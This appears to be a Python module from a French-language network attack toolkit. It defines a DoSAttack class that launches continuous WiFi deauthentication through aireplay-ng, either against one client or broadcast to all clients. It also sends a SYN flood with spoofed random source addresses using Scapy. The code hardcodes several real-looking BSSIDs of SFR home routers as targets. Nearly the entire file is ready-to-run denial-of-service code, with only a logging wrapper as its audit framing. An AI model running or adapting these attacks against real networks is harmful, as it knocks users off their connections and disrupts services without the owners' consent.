import subprocess
import time
import random
import threading
from scapy.all import *
from config.settings import Config
from core.utils.monitor_mode import MonitorMode
from core.utils.logger import AuditLogger

class DoSAttack:
    def __init__(self, interface="wlan0"):
        self.interface = interface
        self.monitor = MonitorMode(interface)
        self.logger = AuditLogger()
        
    def deauth_attack(self, target_bssid, target_client=None, duration=60):
        """Attaque de déauthentification WiFi avec logs en temps réel"""
        try:
            success, msg = self.monitor.start_monitor_mode()
            if not success:
                return False, [msg]
                
            logs = []
            logs.append(f"[*] Attaque de déauthentification sur {target_bssid}")
            
            # Configurer le bon canal (récupérer depuis la config)
            channel = self._get_channel_from_scan(target_bssid)
            if channel:
                subprocess.run(["sudo", "iwconfig", self.monitor.monitor_interface, "channel", str(channel)], capture_output=True)
                logs.append(f"[*] Canal configuré: {channel}")
            
            if target_client:
                logs.append(f"[*] Cible spécifique: {target_client}")
                cmd = [
                    "sudo", Config.TOOLS['aireplay-ng'],
                    "--deauth", "0",
                    "-a", target_bssid,
                    "-c", target_client,
                    self.monitor.monitor_interface
                ]
            else:
                logs.append("[*] Déauthentification broadcast (tous les clients)")
                cmd = [
                    "sudo", Config.TOOLS['aireplay-ng'],
                    "--deauth", "0",
                    "-a", target_bssid,
                    self.monitor.monitor_interface
                ]
            
            # Lancer le processus et capturer la sortie en temps réel
            process = subprocess.Popen(cmd, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, 
                                     universal_newlines=True, bufsize=1)
            
            logs.append(f"[*] Attaque en cours pour {duration} secondes...")
            
            start_time = time.time()
            packets_sent = 0
            
            # Lire la sortie en temps réel
            while time.time() - start_time < duration:
                try:
                    # Lire une ligne avec timeout
                    line = process.stdout.readline()
                    if line:
                        line = line.strip()
                        if "Sending DeAuth" in line:
                            packets_sent += 1
                            timestamp = time.strftime("%H:%M:%S")
                            log_msg = f"[{timestamp}] 📡 {line}"
                            logs.append(log_msg)
                            
                            # Log toutes les 5 paquets pour ne pas spammer
                            if packets_sent % 5 == 0:
                                logs.append(f"[*] 📊 {packets_sent} paquets DeAuth envoyés")
                        
                        elif "Waiting for beacon" in line:
                            logs.append(f"[*] 🔍 {line}")
                        
                        elif "No such BSSID" in line:
                            logs.append(f"[-] ❌ {line}")
                            break
                    
                    time.sleep(0.1)  # Petite pause pour éviter la surcharge CPU
                    
                except:
                    break
            
            process.terminate()
            logs.append(f"[+] ✅ Attaque terminée - {packets_sent} paquets DeAuth envoyés")
            
            self.logger.log_attack("DEAUTH", target_bssid, "SUCCESS", 
                                 {"duration": duration, "packets_sent": packets_sent, "target_client": target_client})
            
            return True, logs
            
        except Exception as e:
            logs.append(f"[-] Erreur attaque déauth: {e}")
            return False, logs
        finally:
            self.monitor.stop_monitor_mode()
    
    def _get_channel_from_scan(self, bssid):
        """Récupère le canal depuis les données de scan"""
        # Pour l'instant, retourne les canaux connus
        known_channels = {
            "1C:57:3E:D1:F3:20": 11,  # SFR_F31F
            "E4:5D:51:97:03:BE": 11,  # SFR_03B8
            "24:95:04:DD:1A:74": 6,   # SFR_1A70
            # Ajouter d'autres BSSIDs si nécessaire
        }
        return known_channels.get(bssid, 11)  # Canal 11 par défaut
    
    def syn_flood_attack(self, target_ip, duration=60):
        """Attaque SYN Flood avec logs détaillés"""
        logs = []
        logs.append(f"[*] Démarrage SYN Flood sur {target_ip}")
        
        try:
            start_time = time.time()
            packets_sent = 0
            
            while time.time() - start_time < duration:
                source_ip = ".".join([str(random.randint(1, 254)) for _ in range(4)])
                source_port = random.randint(1024, 65535)
                
                packet = IP(src=source_ip, dst=target_ip) / TCP(sport=source_port, dport=80, flags="S")
                send(packet, verbose=0)
                packets_sent += 1
                
                if packets_sent % 100 == 0:
                    timestamp = time.strftime("%H:%M:%S")
                    logs.append(f"[{timestamp}] 📡 {packets_sent} paquets SYN envoyés...")
            
            logs.append(f"[+] SYN Flood terminé: {packets_sent} paquets envoyés")
            self.logger.log_attack("SYN_FLOOD", target_ip, "SUCCESS", {"packets": packets_sent})
            
            return True, logs
            
        except Exception as e:
            logs.append(f"[-] Erreur SYN Flood: {e}")
            return False, logs
